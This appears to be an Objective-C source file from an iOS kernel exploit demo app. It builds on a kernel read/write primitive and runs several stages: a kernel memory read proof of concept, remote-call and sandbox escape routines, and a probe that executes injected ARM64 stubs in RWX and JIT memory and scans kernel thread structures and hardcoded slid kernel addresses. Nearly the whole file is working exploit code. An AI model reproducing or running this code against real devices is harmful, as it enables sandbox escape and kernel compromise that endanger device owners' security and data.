#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <sys/wait.h>
#import <sys/signal.h>
#import <setjmp.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>

extern long ptrace(int request, pid_t pid, void* addr, int data);
extern void sys_icache_invalidate(void* start, size_t len);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;

static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (gKmapMin == 0 || gKmapMax <= gKmapMin) return NO;
    if (addr < gKmapMin || addr >= gKmapMax) return NO;
    if (size > gKmapMax - addr) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}

static uint64_t TXMP1Read64(uint64_t addr) {
    uint64_t v = 0;
    TXMP1Read(addr, &v, 8);
    return v;
}

static sigjmp_buf gExecJmp;
static volatile int gExecSig = 0;
static volatile int gExecSiCode = 0;
static void ExecSigHandler(int sig, siginfo_t* si, void* ctx) {
    gExecSig = sig;
    gExecSiCode = si ? si->si_code : 0;
    siglongjmp(gExecJmp, 1);
}

// Executes `mov x0,#0x1337; movk x0,#0x4242,lsl#16; ret` at page p.
// Returns magic 0x42421337 on success, or -1 with sig info filled.
static uint64_t TxmTestExecStub(void* p) {
    uint32_t* code = (uint32_t*)p;
    code[0] = 0xd28266e0U;
    code[1] = 0xf2a84840U;
    code[2] = 0xd65f03c0U;
    sys_icache_invalidate(p, 12);
    __sync_synchronize();
    return 0; // placeholder replaced below by caller after mprotect
}

static int TxmCallExecGuarded(void* p, uint64_t* outVal) {
    struct sigaction sa = {0}, oldSev = {0}, oldBus = {0}, oldIll = {0};
    sa.sa_sigaction = ExecSigHandler;
    sa.sa_flags = SA_SIGINFO | SA_NODEFER;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGSEGV, &sa, &oldSev);
    sigaction(SIGBUS, &sa, &oldBus);
    sigaction(SIGILL, &sa, &oldIll);
    gExecSig = 0; gExecSiCode = 0;
    if (sigsetjmp(gExecJmp, 1) == 0) {
        uint64_t fn = (uint64_t)p;
        uint64_t retv = 0;
        asm volatile("blr %1\n\t"
                     "mov %0, x0\n\t"
                     : "=r"(retv)
                     : "r"(fn)
                     : "x0", "x30", "memory", "cc");
        *outVal = retv;
        sigaction(SIGSEGV, &oldSev, NULL);
        sigaction(SIGBUS, &oldBus, NULL);
        sigaction(SIGILL, &oldIll, NULL);
        return 0;
    } else {
        sigaction(SIGSEGV, &oldSev, NULL);
        sigaction(SIGBUS, &oldBus, NULL);
        sigaction(SIGILL, &oldIll, NULL);
        return gExecSig | (gExecSiCode << 16);
    }
}

static volatile int gP1Stage = 0;
static volatile uint64_t gP1Port = 0;
static volatile uint64_t gP1Addr = 0;
static volatile int gP1MprotectRet = -99, gP1MprotectErrno = 0;
static volatile uint64_t gP1ExecVal = 0;
static volatile int gP1ExecStatus = -1;

static void* P1dWorker(void* arg) {
    (void)arg;
    gP1Port = (uint64_t)pthread_mach_thread_np(pthread_self());
    size_t sz = 0x4000;
    void* p = mmap(NULL, sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    TXMP1_LOG(@"worker mmap ret=%p errno=%d", p, errno);
    if (p != MAP_FAILED) {
        gP1Addr = (uint64_t)p;
        TxmTestExecStub(p); // writes code while RW + icache invalidate
        // also make exec test call on ANOTHER thread via function pointer raw asm works from this worker only if called here
    }
    gP1Stage = 1;
    while (gP1Stage == 1) usleep(2000);
    if (gP1Stage == 2 && p != MAP_FAILED) {
        errno = 0;
        int mr = mprotect(p, sz, PROT_READ | PROT_EXEC);
        gP1MprotectRet = mr; gP1MprotectErrno = errno;
        sys_icache_invalidate(p, 12);
        __sync_synchronize();
        uint64_t ev = 0;
        int est = TxmCallExecGuarded(p, &ev);
        gP1ExecVal = ev; gP1ExecStatus = est;
        TXMP1_LOG(@"worker mprotect(RX) ret=%d errno=%d -> exec status=%#x val=%#llx", mr, errno, est, ev);
        gP1Stage = 3;
    }
    while (gP1Stage != 4) usleep(2000);
    if (p != MAP_FAILED) munmap(p, sz);
    return NULL;
}

// Find a thread's kernel stack by safely scanning wThread fields for pointers
// into kernel VA envelope whose 16KB region contains many kernel text return addrs.
static uint64_t P1dFindKernelStack(uint64_t wThread, uint64_t ktextMin, uint64_t ktextMax) {
    if (!wThread) return 0;
    uint64_t buf[72] = {0}; // 0x240 bytes
    if (!TXMP1Read(wThread, buf, sizeof(buf))) return 0;
    // Print non-zero pointer-looking qwords compactly for analysis
    NSMutableString* s = [NSMutableString string];
    for (int i = 0; i < 72; i++) {
        uint64_t v = RCDemoPointerForAccess(buf[i]);
        if (RCDemoKernelPointer(v) && v >= gKmapMin && v < gKmapMax) {
            [s appendFormat:@"%#x:%#llx ", i * 8, v];
        }
    }
    TXMP1_LOG(@"thread ptr fields: %@", s);

    uint64_t best = 0;
    int bestScore = 0;
    for (int i = 0; i < 72; i++) {
        uint64_t raw = RCDemoPointerForAccess(buf[i]);
        uint64_t prevCand = 0;
        for (int mode = 0; mode < 2; mode++) {
            uint64_t cand = mode == 0 ? raw : (raw & ~0x3fffULL);
            if (cand < gKmapMin || cand >= gKmapMax || cand == prevCand) continue;
            prevCand = cand;
            // sample 16 chunks of 0x400 across 16KB
            uint64_t page[128];
            int kptrs = 0, ok = 0;
            for (int c = 0; c < 16; c++) {
                if (TXMP1Read(cand + (uint64_t)c * 0x400ULL, page, sizeof(page))) {
                    ok++;
                    for (int q = 0; q < 128; q++) {
                        if (page[q] >= ktextMin && page[q] < ktextMax) kptrs++;
                    }
                }
            }
            if (ok >= 12 && kptrs > bestScore) {
                bestScore = kptrs; best = cand;
            }
        }
    }
    TXMP1_LOG(@"P1d best kstack candidate=%#llx kernelTextQwordsOnStack=%d", best, bestScore);
    return bestScore >= 20 ? best : 0;
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1d (exec test + dynamic kstack find + SLIST churn)");
      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed: %@", krw_last_error());
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      uint64_t slide = info.kernelSlide;
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", slide, info.kernelBase);
      gKmapMin = 0xffffffd000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;

      if (!RCDemoResolveTarget(nil)) {
          TXMP1_LOG(@"layout resolve failed");
          krw_deinit();
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, d1 = 0, d2 = 0; uint32_t ctid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &d1, &d2, &ctid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      TXMP1_LOG(@"selfTask=%#llx map=%#llx pmap=%#llx", selfTask, map, pmap);

      // ktext range: runtime kernel __TEXT_EXEC ~ slide + 0xfffffff008134000 .. +0x2a00000
      uint64_t ktextMin = 0xfffffff008000000ULL + slide;
      uint64_t ktextMax = 0xfffffff00b000000ULL + slide;

      uint64_t headAddr = 0xfffffff00ad70058ULL + slide;
      // Measure SLIST head churn over 1s idle
      uint64_t prevH = RCDemoPointerForAccess(TXMP1Read64(headAddr));
      int changes = 0;
      for (int i = 0; i < 100; i++) {
          usleep(10000);
          uint64_t h = RCDemoPointerForAccess(TXMP1Read64(headAddr));
          if (h != prevH) { changes++; prevH = h; }
      }
      TXMP1_LOG(@"SLIST head changes over 1s idle = %d (head=%#llx)", changes, prevH);

      // Userland pure syscall tests: RWX mmap, MAP_JIT (0x800) mmap, mprotect(RWX)
      void* rwx = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANON, -1, 0);
      TXMP1_LOG(@"mmap RWX ret=%p errno=%d", rwx, errno);
      if (rwx != MAP_FAILED) {
          TxmTestExecStub(rwx);
          uint64_t ev = 0; int st2 = TxmCallExecGuarded(rwx, &ev);
          TXMP1_LOG(@"RWX exec status=%#x val=%#llx", st2, ev);
          munmap(rwx, 0x4000);
      }
#ifndef MAP_JIT
#define MAP_JIT 0x0800
#endif
      void* jit = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANON | MAP_JIT, -1, 0);
      TXMP1_LOG(@"mmap MAP_JIT RWX ret=%p errno=%d", jit, errno);
      if (jit != MAP_FAILED) {
          TxmTestExecStub(jit);
          uint64_t ev = 0; int st2 = TxmCallExecGuarded(jit, &ev);
          TXMP1_LOG(@"MAP_JIT RWX direct exec status=%#x val=%#llx", st2, ev);
          int mrj = mprotect(jit, 0x4000, PROT_READ | PROT_EXEC);
          TXMP1_LOG(@"MAP_JIT mprotect(RX) ret=%d errno=%d", mrj, errno);
          munmap(jit, 0x4000);
      }

      gP1Stage = 0; gP1Port = 0; gP1Addr = 0;
      pthread_t wth;
      pthread_create(&wth, NULL, P1dWorker, NULL);
      for (int i = 0; i < 500 && gP1Stage != 1; i++) usleep(2000);

      uint64_t wThread = 0;
      BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gP1Port, &wThread);
      TXMP1_LOG(@"worker thread=%#llx ok=%d", wThread, rok);
      if (rok && wThread) {
          P1dFindKernelStack(wThread, ktextMin, ktextMax);
      }

      gP1Stage = 2;
      for (int i = 0; i < 2000 && gP1Stage != 3; i++) usleep(2000);

      // Also measure SLIST head churn during 200 mprotect(RX) calls
      void* mp = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
      int mp0 = mprotect(mp, 0x4000, PROT_READ | PROT_EXEC);
      int mpChanges = 0;
      uint64_t h0 = RCDemoPointerForAccess(TXMP1Read64(headAddr));
      for (int i = 0; i < 200; i++) {
          mprotect(mp, 0x4000, PROT_READ | PROT_WRITE);
          uint64_t ha = RCDemoPointerForAccess(TXMP1Read64(headAddr));
          mprotect(mp, 0x4000, PROT_READ | PROT_EXEC);
          uint64_t hb = RCDemoPointerForAccess(TXMP1Read64(headAddr));
          if (ha != h0 || hb != h0) mpChanges++;
          h0 = hb;
      }
      TXMP1_LOG(@"mprotect RW/RX loop firstRet=%d SLIST head changed samples=%d/400", mp0, mpChanges);
      if (mp != MAP_FAILED) munmap(mp, 0x4000);

      gP1Stage = 4;
      pthread_join(wth, NULL);
      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS", ds);
      finish(ds == KRWStatusOK);
    });
}
